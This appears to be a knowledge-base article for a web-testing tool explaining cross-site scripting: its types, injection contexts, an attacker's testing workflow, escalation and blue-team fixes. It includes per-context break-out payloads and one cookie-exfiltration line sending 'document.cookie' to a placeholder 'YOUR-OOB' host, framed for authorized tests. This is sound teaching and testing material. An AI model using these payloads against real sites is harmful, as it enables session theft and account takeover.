# Cross-Site Scripting (XSS)

> **Summary:** The app includes attacker-controlled data in a page without proper encoding, so
> the victim's browser runs the attacker's JavaScript. **OWASP:** A03 Injection · **CWE-79**.

## What it is
XSS lets an attacker run JavaScript in another user's browser **in the context of the
vulnerable site**. That script can do anything the user can: steal session cookies/tokens, read
and change page content, make authenticated requests, capture keystrokes, and pivot to full
account takeover.

## How it works (the mechanics)
A web page is HTML. The browser decides what's *data* and what's *code* by its syntax
(`<script>`, `onerror=`, `javascript:`). If user input is dropped into the page without being
**encoded for its context**, the attacker can add new syntax the browser treats as code.

Three types:
- **Reflected** — input in the request is echoed into the immediate response (e.g. a search
  term). Delivered via a crafted link.
- **Stored** — input is saved (comment, profile, filename) and served to other users later.
  Higher impact: it hits everyone who views it.
- **DOM-based** — the vulnerability is entirely client-side: JavaScript reads a *source*
  (`location.hash`, `postMessage`) and writes it to a dangerous *sink* (`innerHTML`, `eval`)
  without encoding. The server may never see the payload.

**Context is everything.** The same input is safe in one place and dangerous in another:
| Where input lands | Example | Break-out needed |
|---|---|---|
| HTML body | `<div>INPUT</div>` | `<script>` / `<img onerror>` |
| Attribute value | `<input value="INPUT">` | close the quote: `"><svg onload=...>` |
| JS string | `var x = "INPUT";` | close the string: `";alert(1)//` |
| URL (href/src) | `<a href="INPUT">` | `javascript:alert(1)` |

## How an attacker thinks
1. "Where does my input show up in the response?" (that's what the **passive Reflected Input
   Detector** finds for you automatically.)
2. "What's the *context* — body, attribute, script, URL?"
3. "What characters survive un-encoded? `< > " ' `?" Inject a harmless marker like `cxss"'<>`
   and look at the raw response.
4. "Which break-out payload fits this context?" Then escalate from `alert(1)` to a real
   impact PoC (cookie/token exfiltration).
5. "Is there a WAF/filter or CSP?" If so, move to encoded/polyglot/bypass payloads, and look
   for a CSP weakness (unsafe-inline, loose `script-src`, JSONP endpoints).

## How to find & prove it (every variant)
- **Passive:** the *Reflected Input Detector* flags un-encoded reflections as you browse.
- **Active:** run the *XSS Prober* workflow — it injects canaries, confirms un-encoded
  reflection, and tells you the context.
- **Payloads:** `payloads/xss/basic.txt` (per context), `polyglots.txt` (unknown context),
  `waf-bypass.txt` (filtered), `dom-sinks.txt` (client-side).
- **Prove each context** the input appears in — body, attribute, script, URL. One blocked
  payload ≠ safe; try the encoded and polyglot variants.
- **Stored XSS:** submit the payload, then view it as another user (or in another feature that
  renders the same data — profile shown in admin panel, filename in a listing, etc.).
- **DOM XSS:** read the JS (HTTPQL `req.ext.eq:.js`), grep for sinks (`innerHTML`, `eval`,
  `document.write`, `$(location.hash)`), trace back to a source you control.
- **Confirm impact, not just alert:** replace `alert(1)` with
  `new Image().src='//YOUR-OOB/'+document.cookie` to show real session theft (authorized tests).

## Impact & escalation
Session/cookie theft → account takeover; CSRF-token theft → act as the user; keylogging and
credential capture via fake forms; worming (self-propagating stored XSS); admin-panel XSS →
full compromise. Reflected XSS + an open redirect or weak CSP often chains into takeover.

## How to fix it (blue team)
1. **Context-aware output encoding** — HTML-encode for HTML, attribute-encode for attributes,
   JS-encode for scripts, URL-encode for URLs. Use the framework's auto-escaping (React, Angular,
   Razor) and don't bypass it (`dangerouslySetInnerHTML`, `v-html`, `|safe`).
2. **Content Security Policy** — a strong `script-src` (nonces/hashes, no `unsafe-inline`) turns
   many XSS into non-events. Defence-in-depth, not a substitute for encoding.
3. **Sanitize rich HTML** with a vetted library (DOMPurify) when you must allow markup.
4. **Avoid dangerous sinks** — prefer `textContent` over `innerHTML`; never `eval`/`new
   Function` on input.
5. **HttpOnly cookies** so XSS can't read the session cookie; short token lifetimes.

## References
- OWASP XSS: https://owasp.org/www-community/attacks/xss/
- PortSwigger XSS labs: https://portswigger.net/web-security/cross-site-scripting
- OWASP XSS Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
